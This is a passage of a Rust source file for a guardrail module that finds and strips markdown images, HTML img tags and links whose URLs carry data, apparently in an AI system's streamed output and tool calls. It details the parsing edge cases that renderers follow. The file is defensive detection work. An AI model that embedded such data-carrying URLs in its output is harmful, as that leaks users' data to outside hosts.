// SPDX-License-Identifier: Apache-2.0
// Copyright (C) 2026 Busbar Inc and contributors

//! `exfil.markdown`: markdown images, HTML images and links whose URL carries data (GUARDRAILS §4.3).
//!
//! The finding range is the whole image or link, so a strip action removes it. Params:
//! `{"allow_hosts": ["cdn.example.com"]}` exempts those hosts and their subdomains.

use std::borrow::Cow;
use std::collections::{HashMap, HashSet, VecDeque};

use url::Url;

use super::{ModFinding, ModuleInstance, OpenCx, ScanCx};

/// The module name.
pub const NAME: &str = "exfil_markdown";

/// Variant ids, as in `definitions/exfil.markdown/def.yaml`.
const IMAGE: &str = "image";
const HTML_IMG: &str = "html_img";
const LINK: &str = "link";

/// Where a URL was written, which decides how it is decoded before it is checked.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Syntax {
    /// A markdown destination: backslash escapes and `;`-terminated character references are decoded.
    Markdown,
    /// An autolink: character references only (backslash escapes do not work inside autolinks).
    Autolink,
    /// An HTML attribute value: character references, numeric ones also without `;`.
    Html,
}

// Bytes walked by the parts of a scan that must stay linear, for the work tests.
work_counter!(usize);

/// Longest link label (CommonMark allows 999 characters).
const MAX_LABEL: usize = 999;
const MAX_URL: usize = 4096;
/// The bytes of a truncated URL read to find its scheme and host.
const CUT_HEAD: usize = 256;
const MAX_TITLE: usize = 1024;
const MAX_PARAMS: usize = 8;
const MAX_QUERY: usize = 256;

struct Instance {
    allow: Vec<String>,
}

/// The `allow_hosts` param, each entry IDNA-normalised (lowercase punycode, no trailing dot) the way the `url`
/// crate spells the host it is compared with.
fn parse_allow(g: &str, params: &serde_json::Value) -> Result<Vec<String>, String> {
    crate::modules::parse_allow_hosts(g, params, "a bare host name", |s| {
        let h = s.trim_start_matches("*.").trim_end_matches('.');
        if h.is_empty()
            || h.bytes().any(|b| {
                b.is_ascii_whitespace() || matches!(b, b'/' | b':' | b'@' | b'?' | b'#' | b'\\')
            })
        {
            return None;
        }
        let u = Url::parse(&format!("http://{h}/")).ok()?;
        let h = u.host_str()?.trim_end_matches('.').to_ascii_lowercase();
        (!h.is_empty()).then_some(h)
    })
}

/// Open the module.
pub fn open(cx: &OpenCx<'_>) -> Result<Box<dyn ModuleInstance>, String> {
    let allow = parse_allow(cx.guardrail, cx.params)?;
    Ok(Box::new(Instance { allow }))
}

impl ModuleInstance for Instance {
    fn scans_unescaped_tool_call(&self) -> bool {
        true
    }
    fn scan(&self, text: &[u8], cx: &ScanCx<'_>, out: &mut Vec<ModFinding>) {
        self.scan_bytes(text, cx.continued, cx.open, out);
        if cx.decoded != text {
            let mut raw = Vec::new();
            self.scan_bytes(cx.decoded, cx.continued, cx.open, &mut raw);
            for mut f in raw {
                f.decoded = true;
                out.push(f);
            }
        }
    }
}

impl Instance {
    fn scan_bytes(&self, text: &[u8], continued: bool, open: bool, out: &mut Vec<ModFinding>) {
        // Invalid UTF-8 (a stray byte, a window cut mid-character) is not a reason to skip the text: the
        // parsing below works on bytes, and an invalid byte in a URL is read as U+FFFD, as renderers do.
        let closes = bracket_pairs(text, &[]);
        let spans = code_spans(text);
        let code_closes = if spans.is_empty() {
            HashMap::new()
        } else {
            bracket_pairs(text, &spans)
        };
        // Each definition's URL is judged once, however many images refer to it. A label counts as carrying
        // data when any of its definitions does: which one a renderer uses depends on block structure this
        // module does not parse (a line in a code block or after other text defines nothing). In a continued
        // streaming window, also report a hitting definition's own range so a reference image from an earlier
        // window whose definition arrives later is still caught.
        let mut defs: HashMap<String, bool> = HashMap::new();
        for (label, url, cut, def_start, def_end) in definitions(text) {
            let hit = self.carries_data(&url, Syntax::Markdown, cut);
            if hit && continued {
                Self::push(out, IMAGE, def_start, def_end);
            }
            *defs.entry(label).or_insert(false) |= hit;
        }
        let stops = dest_stops(text, closes.values().chain(code_closes.values()).copied());
        let mut doc = Doc {
            t: text,
            open,
            closes,
            code_closes,
            defs,
            stops,
            tails: HashMap::new(),
            title_closers: None,
            dest_angles: HashSet::new(),
        };
        let mut tags = ImgTags::new(text, continued);
        let mut i = 0;
        while i < text.len() {
            let Some(off) = memchr::memchr2(b'[', b'<', &text[i..]) else {
                break;
            };
            i += off;
            if text[i] == b'[' {
                self.bracket(&mut doc, i, out);
            } else if img_name(text, i).is_some() {
                // Also in an angle-bracket destination: a code span or an outer link can make that literal.
                self.img_tag(text, i, &mut tags, out);
            } else if !doc.dest_angles.contains(&i) {
                self.autolink(text, i, out);
            }
            i += 1;
        }
    }
}

/// What a scan works out once per text.
struct Doc<'a> {
    /// The text.
    t: &'a [u8],
    /// Whether the stream is still open (more tokens may follow).
    open: bool,
    /// The matching `]` of every `[`.
    closes: HashMap<usize, usize>,
    /// The same when brackets in code spans are not counted, as CommonMark reads them; empty when the text has
    /// no code span. Both pairings are checked, so a code span this module misjudges hides nothing.
    code_closes: HashMap<usize, usize>,
    /// Reference definitions: normalised label to whether its URL carries data.
    defs: HashMap<String, bool>,
    /// Where the unbracketed inline destination starting at each position stops (see `dest_stops`).
    stops: HashMap<usize, usize>,
    /// The end of an inline image or link by the position its destination ends at (see `inline_tail`).
    tails: HashMap<usize, Option<usize>>,
    /// Lazily precomputed positions of unescaped title closers (`"`, `'`, `)`).
    title_closers: Option<TitleClosers>,
    /// Each `<` that opens the angle-bracket destination of a parsed image or link: part of that
    /// destination, not an autolink. Img tags are read there all the same (see `scan`).
    dest_angles: HashSet<usize>,
}

struct TitleClosers {
    dquote: Vec<usize>,
    squote: Vec<usize>,
    rparen: Vec<usize>,
}

impl TitleClosers {
    fn build(t: &[u8]) -> Self {
        let mut dquote = Vec::new();
        let mut squote = Vec::new();
        let mut rparen = Vec::new();
        let mut k = 0usize;
        while k < t.len() {
            work(1);
            match t[k] {
                b'\\' => k += 2,
                b'"' => {
                    dquote.push(k);
                    k += 1;
                }
                b'\'' => {
                    squote.push(k);
                    k += 1;
                }
                b')' => {
                    rparen.push(k);
                    k += 1;
                }
                _ => k += 1,
            }
        }
        Self {
            dquote,
            squote,
            rparen,
        }
    }

    fn next_closer(&self, close: u8, from: usize, limit: usize) -> Option<usize> {
        let list = match close {
            b'"' => &self.dquote,
            b'\'' => &self.squote,
            _ => &self.rparen,
        };
        work(1);
        let idx = list.partition_point(|&pos| pos < from);
        list.get(idx).copied().filter(|&pos| pos < limit)
    }
}

impl Instance {
    /// Whether the (decoded) URL carries data and its host is not allowed. `truncated`: the URL was longer
    /// than this module reads, which is itself data-carrying, so only the scheme and host are checked.
    fn hit(&self, url: &str, truncated: bool) -> bool {
        work(url.len());
        suspicious(url, &self.allow, truncated)
    }

    /// Report the image or link over `start..end`.
    fn push(out: &mut Vec<ModFinding>, variant: &str, start: usize, end: usize) {
        out.push(ModFinding {
            variant: variant.to_owned(),
            start,
            end,
            confidence: if variant == LINK { 0.85 } else { 0.9 },
            decoded: false,
        });
    }

    /// Whether the URL `url`, written in `syntax`, carries data. `truncated`: it was cut (see `hit_cut`).
    fn carries_data(&self, url: &str, syntax: Syntax, truncated: bool) -> bool {
        if truncated {
            self.hit_cut(url, syntax)
        } else {
            self.hit(&decode_refs(url, syntax), false)
        }
    }

    /// Whether a truncated URL (`raw`, written in `syntax`) is an http(s) URL whose host is not allowed. Only
    /// its scheme and host are judged, and they come first, so only its first `CUT_HEAD` bytes are read: cut
    /// destinations that overlap (`[](` repeated) each cost a constant instead of `MAX_URL`. When its
    /// authority runs past them the host is unknown, and the URL is judged by its scheme alone.
    fn hit_cut(&self, raw: &str, syntax: Syntax) -> bool {
        let mut k = raw.len().min(CUT_HEAD);
        while !raw.is_char_boundary(k) {
            k -= 1;
        }
        let head = &raw[..k];
        // Cut just after a raw `/`, `?`, or a `#` that is not part of a numeric character reference (`&#...`).
        // Neither a character reference nor a markdown escape spans `/` or `?`, so when the decoded prefix is
        // already an http(s) URL whose authority ends, it parses to the same scheme and host.
        let bytes = head.as_bytes();
        if let Some(p) = bytes.iter().enumerate().rposition(|(idx, &b)| {
            matches!(b, b'/' | b'?') || (b == b'#' && (idx == 0 || bytes[idx - 1] != b'&'))
        }) {
            let pre = decode_refs(&head[..=p], syntax);
            if http_like(&pre) && authority_ends(&pre) {
                return self.hit(&pre, true);
            }
        }
        work(head.len());
        let clean = strip_cut_tail(head, syntax);
        http_like_or_prefix(&decode_refs(clean, syntax))
    }

    /// `[` at `i`: an inline or reference image, or an inline link, reported once when either bracket pairing
    /// gives it a data-carrying URL.
    fn bracket(&self, doc: &mut Doc<'_>, i: usize, out: &mut Vec<ModFinding>) {
        let image = i > 0 && doc.t[i - 1] == b'!';
        let variant = if image { IMAGE } else { LINK };
        let start = if image { i - 1 } else { i };
        let plain = doc.closes.get(&i).copied();
        let coded = doc
            .code_closes
            .get(&i)
            .copied()
            .filter(|&j| Some(j) != plain);
        for (j, in_code) in [(plain, false), (coded, true)] {
            let Some(j) = j else {
                continue;
            };
            if let Some(end) = self.bracket_end(doc, i, j, in_code) {
                Self::push(out, variant, start, end);
                return;
            }
        }
    }

    /// The end of the image or link whose text runs from the `[` at `i` to the `]` at `j`, when its URL carries
    /// data. `in_code`: the brackets were paired without those in code spans.
    fn bracket_end(&self, doc: &mut Doc<'_>, i: usize, j: usize, in_code: bool) -> Option<usize> {
        let t = doc.t;
        let image = i > 0 && t[i - 1] == b'!';
        match t.get(j + 1) {
            Some(b'(') => {
                if let Some((us, ue, end, cut)) = parse_inline(
                    t,
                    j + 1,
                    doc.open,
                    &doc.stops,
                    &mut doc.tails,
                    &mut doc.title_closers,
                ) {
                    if t[us - 1] == b'<' {
                        doc.dest_angles.insert(us - 1);
                    }
                    // A cut destination is judged by its head only (see `hit_cut`).
                    let ue = if cut { ue.min(us + CUT_HEAD) } else { ue };
                    let url = String::from_utf8_lossy(&t[us..ue]);
                    return self
                        .carries_data(&url, Syntax::Markdown, cut)
                        .then_some(end);
                }
            }
            Some(b'[') if image => {
                let pairs = if in_code {
                    &doc.code_closes
                } else {
                    &doc.closes
                };
                if let Some(&k) = pairs.get(&(j + 1)) {
                    let label = if k == j + 2 {
                        &t[i + 1..j]
                    } else {
                        &t[j + 2..k]
                    };
                    return ref_hit(&doc.defs, label).then_some(k + 1);
                }
            }
            _ => {}
        }
        // Not an inline destination or a full or collapsed reference: CommonMark reads `![label]` as a
        // shortcut reference (`![a](not a link)` with `[a]: url` is the image of `url`, then the text).
        (image && ref_hit(&doc.defs, &t[i + 1..j])).then_some(j + 1)
    }

    /// The HTML img tag at the `<` at `i`, reported when its `src` or `srcset` carries data. Every tag is judged
    /// on its own, also one inside another: whether the outer one is a tag or text (code, a comment, an HTML
    /// block, a link destination) depends on the renderer, and a wrong guess would hide a tag the browser loads.
    /// Only a tag inside a reported one, or in the attributes of a tag that opens the text, is skipped.
    fn img_tag(&self, t: &[u8], i: usize, tags: &mut ImgTags, out: &mut Vec<ModFinding>) {
        // Never closed: text, not a tag.
        let Some(tag) = tags.at(i) else {
            return;
        };
        if tag.end <= tags.reported_until || tags.in_opening(i) {
            return;
        }
        let hit = tag.src.is_some_and(|v| self.value_hit(t, v, false, tags))
            || tag.srcset.is_some_and(|v| self.value_hit(t, v, true, tags));
        if hit {
            tags.reported_until = tag.end;
            Self::push(out, HTML_IMG, i, tag.end);
        }
    }

    /// Whether the value `v` of a `src` (or, with `srcset`, of a `srcset`) makes the browser fetch a
    /// data-carrying URL. Tags that overlap can share a value, so each is judged once. Two values in the same
    /// quotes never overlap, but unquoted ones can (`<img/src=` repeated): one longer than `MAX_URL` is cut, as
    /// other destinations are, so each costs a bounded amount.
    fn value_hit(&self, t: &[u8], v: Value, srcset: bool, tags: &mut ImgTags) -> bool {
        if let Some(&hit) = tags.judged.get(&v.start) {
            return hit;
        }
        // An invalid byte is read as U+FFFD, as the browser reads it.
        let hit = if !v.quoted && v.end - v.start > MAX_URL {
            let raw = &t[v.start..v.end];
            // Commas before the URL of a `srcset` are skipped.
            let commas = raw.iter().take_while(|&&b| srcset && b == b',').count();
            work(commas);
            let head = &raw[commas..raw.len().min(commas + CUT_HEAD)];
            // An unquoted `srcset` holds one URL, unless a character reference spells the whitespace between
            // two: then the cut may drop a URL that carries data, so the value is reported.
            (srcset && tags.has_ref(v))
                || self.hit_cut(&String::from_utf8_lossy(head), Syntax::Html)
        } else {
            let raw = String::from_utf8_lossy(&t[v.start..v.end]);
            let decoded = decode_refs(&raw, Syntax::Html);
            if srcset {
                let mut urls = Vec::new();
                srcset_urls(&decoded, &mut urls);
                urls.iter().any(|u| self.hit(u, false))
            } else {
                self.hit(&decoded, false)
            }
        };
        tags.judged.insert(v.start, hit);
        hit
    }

    /// The autolink at the `<` at `i`, if there is one.
    fn autolink(&self, t: &[u8], i: usize, out: &mut Vec<ModFinding>) {
        let rest = &t[i + 1..];
        let http = rest.len() > 8
            && (rest[..7].eq_ignore_ascii_case(b"http://")
                || rest[..8].eq_ignore_ascii_case(b"https://"));
        if !http {
            return;
        }
        // No length cap: the scan stops at the next `<`, so autolink scans never overlap.
        for (k, &c) in rest.iter().enumerate() {
            if c == b'>' {
                let url = String::from_utf8_lossy(&rest[..k]);
                if self.carries_data(&url, Syntax::Autolink, false) {
                    Self::push(out, LINK, i, i + 1 + k + 1);
                }
                return;
            }
            if c.is_ascii_whitespace() || c == b'<' {
                return;
            }
        }
    }
}

/// The length of the tag name when the `<` at `i` starts an img tag. The HTML tree builder turns an `image`
/// start tag into `img` (WHATWG 13.2.6.4.7).
fn img_name(t: &[u8], i: usize) -> Option<usize> {
    let rest = &t[i + 1..];
    let named = |name: &[u8]| {
        let n = name.len();
        rest.len() > n
            && rest[..n].eq_ignore_ascii_case(name)
            && (is_html_ws(rest[n]) || rest[n] == b'/')
    };
    if named(&b"img"[..]) {
        Some(3)
    } else if named(&b"image"[..]) {
        Some(5)
    } else {
        None
    }
}

/// An attribute value: where it starts and ends (without its quotes), and whether it is quoted.
#[derive(Clone, Copy)]
struct Value {
    start: usize,
    end: usize,
    quoted: bool,
}

/// An img tag that closes, as an HTML tokenizer reads it: where it starts and ends (exclusive), and its `src`
/// and `srcset` values (the first of each attribute counts, as in HTML).
#[derive(Clone, Copy)]
struct Tag {
    start: usize,
    end: usize,
    src: Option<Value>,
    srcset: Option<Value>,
}

/// The img tags of a text, and what a scan has found out about them.
#[derive(Default)]
struct ImgTags {
    /// The tags that close, in order.
    tags: Vec<Tag>,
    /// The tag that opens the text, when every renderer reads it as a tag (see `opens_text`).
    opening: Option<(usize, usize)>,
    /// The position of each `&`; empty when there are no tags.
    refs: Vec<usize>,
    /// Whether the attribute value starting at each position carries data.
    judged: HashMap<usize, bool>,
    /// The end of the last tag reported.
    reported_until: usize,
}

impl ImgTags {
    /// `continued`: the text may start in the middle of a response, so nothing is known to open it.
    fn new(t: &[u8], continued: bool) -> Self {
        let tags = close_tags(t);
        let Some(first) = tags.first() else {
            return Self::default();
        };
        let opening = (first.start, first.end);
        Self {
            opening: (!continued && opens_text(t, first.start, first.end)).then_some(opening),
            refs: memchr::memchr_iter(b'&', t).collect(),
            tags,
            ..Self::default()
        }
    }

    /// The tag whose `<` is at `i`, if it closes.
    fn at(&self, i: usize) -> Option<Tag> {
        let k = self.tags.binary_search_by_key(&i, |tag| tag.start).ok()?;
        Some(self.tags[k])
    }

    /// Whether `i` is in the attributes of the tag that opens the text.
    fn in_opening(&self, i: usize) -> bool {
        self.opening.is_some_and(|(s, e)| s < i && i < e)
    }

    /// Whether the value may hold a character reference.
    fn has_ref(&self, v: Value) -> bool {
        let k = self.refs.partition_point(|&p| p < v.start);
        self.refs.get(k).is_some_and(|&p| p < v.end)
    }
}

/// Whether the tag over `start..end` opens the text and is a tag to every renderer. Nothing before it can make it
/// text, CommonMark accepts it, and nothing in it can start another block or a table: it has no `|`, and each
/// further line starts with a letter, a digit or `<` and ends no paragraph. When in doubt this is false, which
/// hides nothing.
fn opens_text(t: &[u8], start: usize, end: usize) -> bool {
    let tag = &t[start..end];
    let plain = |line: &[u8]| {
        let first = line.iter().find(|&&b| !matches!(b, b' ' | b'\t'));
        first.is_some_and(|&b| b.is_ascii_alphanumeric() || b == b'<')
    };
    // Four spaces would make it indented code.
    start <= 3
        && t[..start].iter().all(|&b| b == b' ')
        && Grammar::accepts(tag)
        && !tag.contains(&b'|')
        && tag.split(|&b| matches!(b, b'\n' | b'\r')).all(plain)
        && paragraph_breaks(&t[..end]).iter().all(|&b| b <= start)
}

/// The end of the line that starts at `at` (without its line ending), and where the next one starts.
fn line_end(t: &[u8], at: usize) -> (usize, usize) {
    let end = memchr::memchr2(b'\n', b'\r', &t[at..]).map_or(t.len(), |n| at + n);
    work(end - at + 1);
    let crlf = t.get(end) == Some(&b'\r') && t.get(end + 1) == Some(&b'\n');
    (end, end + 1 + usize::from(crlf))
}

/// The starts of the lines that end a paragraph: blank ones, those that open another block (a heading, a list
/// item, a fence, a deeper block quote, a rule, an HTML block), and those after a heading or a fence.
fn paragraph_breaks(t: &[u8]) -> Vec<usize> {
    let mut v = Vec::new();
    let mut at = 0;
    // The block quote depth of the paragraph so far, whether there is one, and whether it is in a numbered list.
    let (mut depth, mut open, mut numbered) = (0usize, false, false);
    // Whether the line before is a heading or a fence, which no line continues.
    let mut single = false;
    while at < t.len() {
        let (end, next) = line_end(t, at);
        let (quotes, rest) = quote_prefix(&t[at..end]);
        let blank = rest.trim_ascii().is_empty();
        let number = item_number(rest);
        // Only `1.` interrupts a paragraph, but any number continues a list.
        let item = number.is_some_and(|one| one || numbered || !open);
        if blank || single || quotes > depth || item || opens_block(rest) {
            v.push(at);
            depth = quotes;
        }
        numbered = !blank && (numbered || item);
        single = single_line(item_text(rest));
        open = !blank && !single;
        at = next;
    }
    v
}

/// The number of block quote markers that start `line`, and what follows them.
fn quote_prefix(line: &[u8]) -> (usize, &[u8]) {
    let mut depth = 0;
    let mut p = 0;
    loop {
        let q = p + indent(&line[p..]);
        if q - p > 3 || line.get(q) != Some(&b'>') {
            return (depth, &line[p..]);
        }
        depth += 1;
        p = q + 1;
        if matches!(line.get(p), Some(b' ' | b'\t')) {
            p += 1;
        }
    }
}

/// The number of spaces `line` starts with.
fn indent(line: &[u8]) -> usize {
    line.iter().take_while(|&&b| b == b' ').count()
}

/// `line` without its indentation, unless that is deep enough to continue a paragraph.
fn block_text(line: &[u8]) -> &[u8] {
    match indent(line) {
        n @ 0..=3 => &line[n..],
        _ => &[],
    }
}

/// The length of the list item marker at the start of `r`, when whitespace follows it.
fn marker_len(r: &[u8]) -> Option<usize> {
    let digits = r.iter().take(10).take_while(|b| b.is_ascii_digit()).count();
    let n = match r.first()? {
        b'-' | b'+' | b'*' => 1,
        _ if (1..=9).contains(&digits) && matches!(r.get(digits), Some(b'.' | b')')) => digits + 1,
        _ => return None,
    };
    matches!(r.get(n), Some(b' ' | b'\t')).then_some(n)
}

/// Whether `line` starts a numbered list item, and whether its number is 1.
fn item_number(line: &[u8]) -> Option<bool> {
    let r = block_text(line);
    let n = marker_len(r).filter(|_| r[0].is_ascii_digit())?;
    (!r[n..].trim_ascii().is_empty()).then_some(n == 2 && r[0] == b'1')
}

/// `line` after any list item markers, without its indentation (see `block_text`).
fn item_text(mut line: &[u8]) -> &[u8] {
    loop {
        let r = block_text(line);
        let Some(n) = marker_len(r) else {
            return r;
        };
        line = &r[n + 1..];
    }
}

/// The character and length of the code fence that `r` starts with, if it opens a fenced code block.
fn fence(r: &[u8]) -> Option<(u8, usize)> {
    let c = *r.first()?;
    if !matches!(c, b'`' | b'~') {
        return None;
    }
    let run = r.iter().take_while(|&&b| b == c).count();
    (run >= 3 && (c == b'~' || !r[run..].contains(&b'`'))).then_some((c, run))
}

/// Whether `r` is a heading or a code fence: a line that no later line continues.
fn single_line(r: &[u8]) -> bool {
    let marks = r.iter().take_while(|&&b| b == b'#').count();
    let heading = (1..=6).contains(&marks) && matches!(r.get(marks), None | Some(b' ' | b'\t'));
    heading || fence(r).is_some()
}

/// The tags that start an HTML block even in a paragraph (CommonMark 4.6, kinds 1 and 6).
const HTML_BLOCKS: &str = "address article aside base basefont blockquote body caption center col colgroup dd \
    details dialog dir div dl dt fieldset figcaption figure footer form frame frameset h1 h2 h3 h4 h5 h6 head \
    header hr html iframe legend li link main menu menuitem nav noframes ol optgroup option p param pre script \
    search section style summary table tbody td textarea tfoot th thead title tr track ul";

/// Whether `r` starts an HTML block that ends a paragraph.
fn html_block(r: &[u8]) -> bool {
    let after = r.get(1..).unwrap_or_default();
    match after.first() {
        Some(b'?') => return true,
        Some(b'!') => {
            return after.starts_with(b"!--")
                || after.starts_with(b"![CDATA[")
                || after.get(1).is_some_and(u8::is_ascii_alphabetic);
        }
        _ => {}
    }
    let name = after.strip_prefix(b"/").unwrap_or(after);
    let n = name
        .iter()
        .take_while(|b| b.is_ascii_alphanumeric())
        .count();
    let ends = matches!(name.get(n), None | Some(b' ' | b'\t' | b'>'));
    (ends || name[n..].starts_with(b"/>"))
        && HTML_BLOCKS
            .split(' ')
            .any(|b| name[..n].eq_ignore_ascii_case(b.as_bytes()))
}

/// Whether `line` opens a block other than a numbered list item, or underlines a heading.
fn opens_block(line: &[u8]) -> bool {
    let r = block_text(line);
    let Some(&c) = r.first() else {
        return false;
    };
    match c {
        b'#' | b'`' | b'~' => single_line(r),
        b'<' => html_block(r),
        b'=' | b'-' | b'+' | b'*' | b'_' => {
            let run = r.iter().take_while(|&&b| b == c).count();
            let bare = r[run..].trim_ascii().is_empty();
            let item = marker_len(r).is_some() && !bare;
            let marks = r.iter().filter(|&&b| b == c).count();
            let rule = matches!(c, b'-' | b'*' | b'_')
                && marks >= 3
                && r.iter().all(|&b| b == c || matches!(b, b' ' | b'\t'));
            item || rule || (matches!(c, b'=' | b'-') && bare)
        }
        _ => false,
    }
}

/// The code spans in the text: a run of backticks up to the next run of the same length in the same paragraph.
/// A backslash escapes the backtick after it only outside a code span.
fn code_spans(t: &[u8]) -> Vec<(usize, usize)> {
    let mut spans = Vec::new();
    // Where the runs of each length start.
    let mut runs: HashMap<usize, Vec<usize>> = HashMap::new();
    let mut k = 0;
    while let Some(n) = memchr::memchr(b'`', &t[k..]) {
        let s = k + n;
        k = s + backticks(t, s);
        runs.entry(k - s).or_default().push(s);
    }
    if runs.is_empty() {
        return spans;
    }
    let breaks = paragraph_breaks(t);
    let mut next_break = 0;
    k = 0;
    while let Some(n) = memchr::memchr2(b'`', b'\\', &t[k..]) {
        work(1);
        k += n;
        if t[k] == b'\\' {
            k += escape_len(t, k);
            continue;
        }
        while breaks.get(next_break).is_some_and(|&b| b <= k) {
            next_break += 1;
        }
        let limit = breaks.get(next_break).copied().unwrap_or(t.len());
        let len = backticks(t, k);
        let from = k + len;
        let close = runs
            .get(&len)
            .and_then(|v| v.get(v.partition_point(|&p| p < from)))
            .filter(|&&p| p < limit);
        k = match close {
            Some(&p) => {
                spans.push((k, p + len));
                p + len
            }
            None => from,
        };
    }
    spans
}

/// The length of the run of backticks at `k`.
fn backticks(t: &[u8], k: usize) -> usize {
    t[k..].iter().take_while(|&&b| b == b'`').count()
}

/// The length of what the backslash at `k` stands for: with the ASCII punctuation it escapes, or itself alone
/// (CommonMark).
fn escape_len(t: &[u8], k: usize) -> usize {
    if t.get(k + 1).is_some_and(u8::is_ascii_punctuation) {
        2
    } else {
        1
    }
}

/// Whether the reference label `l` (the text between its brackets) names a definition whose URL carries
/// data. A CommonMark label holds no unescaped bracket; the walk stops at the first one, so the walks of all
/// labels in a text start after distinct `[` and never overlap, and only a label without one is normalised.
fn ref_hit(defs: &HashMap<String, bool>, l: &[u8]) -> bool {
    if defs.is_empty() {
        return false;
    }
    let mut k = 0;
    while k < l.len() {
        match l[k] {
            b'\\' => k += 1,
            b'[' | b']' => {
                work(k);
                return false;
            }
            _ => {}
        }
        k += 1;
    }
    work(l.len());
    defs.get(&norm_label(l)).copied().unwrap_or(false)
}

/// Skip a CommonMark autolink (`<scheme:...>`) or inline HTML tag (`<tag...>`) starting at `<`.
fn skip_angle_inline(t: &[u8], i: usize) -> Option<usize> {
    let first = *t.get(i + 1)?;
    if !(first.is_ascii_alphabetic() || matches!(first, b'/' | b'!' | b'?')) {
        return None;
    }
    let mut k = i + 2;
    let mut quote: Option<u8> = None;
    let limit = t.len().min(i + 4096);
    while k < limit {
        let b = t[k];
        if let Some(q) = quote {
            if b == q {
                quote = None;
            }
        } else if b == b'>' {
            return Some(k + 1);
        } else if b == b'"' || b == b'\'' {
            quote = Some(b);
        } else if b == b'<' || b == b'\n' || b == b'\r' {
            return None;
        }
        k += 1;
    }
    None
}

/// The matching `]` of every `[` in the text outside the ranges in `skip` (sorted, disjoint), in one linear pass
/// (backslash escapes, autolinks and HTML tags honoured). Image and link text has no length limit, so the match is
/// not capped.
fn bracket_pairs(t: &[u8], skip: &[(usize, usize)]) -> HashMap<usize, usize> {
    let mut m = HashMap::new();
    let mut stack: Vec<usize> = Vec::new();
    let mut next = 0;
    let mut k = 0;
    while k < t.len() {
        if let Some(&(s, e)) = skip.get(next) {
            if k >= s {
                next += 1;
                k = k.max(e);
                continue;
            }
        }
        match t[k] {
            b'\\' => k += 1,
            b'<' if !stack.is_empty() => {
                if let Some(after) = skip_angle_inline(t, k) {
                    k = after;
                    continue;
                }
            }
            b'[' => stack.push(k),
            b']' => {
                if let Some(o) = stack.pop() {
                    m.insert(o, k);
                }
            }
            _ => {}
        }
        k += 1;
    }
    m
}

fn is_ws(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\n' | b'\r')
}

/// Whitespace between the parts of an HTML tag (WHATWG 13.2.5: tab, line feed, form feed, space; a carriage
/// return is read as a line feed).
fn is_html_ws(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\n' | b'\x0c' | b'\r')
}

/// Where the unbracketed inline destination starting at each candidate position stops: the position the
/// walk in `parse_inline` would end at (whitespace or a control byte, a `)` that closes no `(` opened in the
/// destination, `MAX_URL` bytes, or the end of the text). One pass for all candidates, so destinations that
/// overlap (`[](` repeated) share the walk instead of each walking up to `MAX_URL` bytes.
fn dest_stops(t: &[u8], closers: impl Iterator<Item = usize>) -> HashMap<usize, usize> {
    let mut starts: Vec<usize> = Vec::new();
    for j in closers {
        if t.get(j + 1) != Some(&b'(') {
            continue;
        }
        let mut p = j + 2;
        while p < t.len() && is_ws(t[p]) {
            p += 1;
        }
        if p < t.len() && t[p] != b'<' {
            starts.push(p);
        }
    }
    let mut stops = HashMap::with_capacity(starts.len());
    if starts.is_empty() {
        return stops;
    }
    starts.sort();
    starts.dedup();
    // Open destinations and the parenthesis depth (relative to `d`) at their start, oldest first. A `)` at
    // the depth a destination started at closes it, so the depths never decrease from front to back.
    let mut pending: VecDeque<(usize, i64)> = VecDeque::new();
    let mut d = 0i64;
    let mut next = 0usize;
    let mut x = 0usize;
    loop {
        if pending.is_empty() {
            // Nothing open: go to the next start. A start never follows a backslash (it follows `(` or
            // whitespace), so the escape pairing from there is the one its own walk sees.
            let Some(&s) = starts.get(next) else {
                break;
            };
            x = x.max(s);
        }
        while let Some(&s) = starts.get(next) {
            if s > x {
                break;
            }
            // A start skipped by an escape (not expected) is left to `parse_inline`'s own walk.
            if s == x {
                pending.push_back((s, d));
            }
            next += 1;
        }
        while let Some(&(s, _)) = pending.front() {
            if x - s < MAX_URL {
                break;
            }
            stops.insert(s, x);
            pending.pop_front();
        }
        if pending.is_empty() {
            continue;
        }
        if x >= t.len() {
            for (s, _) in pending.drain(..) {
                stops.insert(s, x);
            }
            continue;
        }
        work(1);
        let c = t[x];
        if is_ws(c) || c < 0x20 {
            for (s, _) in pending.drain(..) {
                stops.insert(s, x);
            }
        } else if c == b'\\' {
            x += escape_len(t, x);
            continue;
        } else if c == b'(' {
            d += 1;
        } else if c == b')' {
            while let Some(&(s, sd)) = pending.back() {
                if sd != d {
                    break;
                }
                stops.insert(s, x);
                pending.pop_back();
            }
            d -= 1;
        }
        x += 1;
    }
    stops
}

/// Where the walk of the angle-bracket destination starting at `us` stops: at its `>`, or where it proves to be
/// none (a line ending, an unescaped `<`, `max` bytes, the end of the text). Stopping at the next `<` keeps
/// these walks from overlapping. A backslash-escaped `<` or `>` is part of the destination (CommonMark).
fn angle_stop(t: &[u8], us: usize, max: usize) -> usize {
    let mut k = us;
    while k < t.len() && k - us < max && !matches!(t[k], b'>' | b'\n' | b'<') {
        if t[k] == b'\\' && k + 1 < t.len() && t[k + 1] != b'\n' {
            k += 2;
        } else {
            k += 1;
        }
    }
    work(k - us);
    k
}

/// Parse `(dest "title")` starting at the `(`. Returns (dest start, dest end, end after `)`, truncated). A
/// destination longer than `MAX_URL` is cut there and returned as truncated, with the image ending at the cut;
/// a title longer than `MAX_TITLE` ends the image at the cut. Neither makes the image disappear. `stops` and
/// `tails` (see `dest_stops`, `inline_tail`) keep overlapping destinations from being walked again.
fn parse_inline(
    t: &[u8],
    open: usize,
    stream_open: bool,
    stops: &HashMap<usize, usize>,
    tails: &mut HashMap<usize, Option<usize>>,
    title_closers: &mut Option<TitleClosers>,
) -> Option<(usize, usize, usize, bool)> {
    let mut p = open + 1;
    let ws_start = p;
    while p < t.len() && is_ws(t[p]) {
        p += 1;
    }
    work(p - ws_start);
    let (us, ue);
    if t.get(p) == Some(&b'<') {
        us = p + 1;
        let k = angle_stop(t, us, MAX_URL);
        if (k - us >= MAX_URL && k < t.len()) || (stream_open && k == t.len() && k > us) {
            return Some((us, k, k, true));
        }
        if t.get(k) != Some(&b'>') {
            return None;
        }
        ue = k;
        p = k + 1;
    } else {
        us = p;
        if let Some(&e) = stops.get(&us) {
            p = e;
        } else {
            let mut depth = 0usize;
            while p < t.len() && p - us < MAX_URL {
                work(1);
                let c = t[p];
                if is_ws(c) || c < 0x20 {
                    break;
                }
                if c == b'\\' {
                    p += escape_len(t, p);
                    continue;
                }
                if c == b'(' {
                    depth += 1;
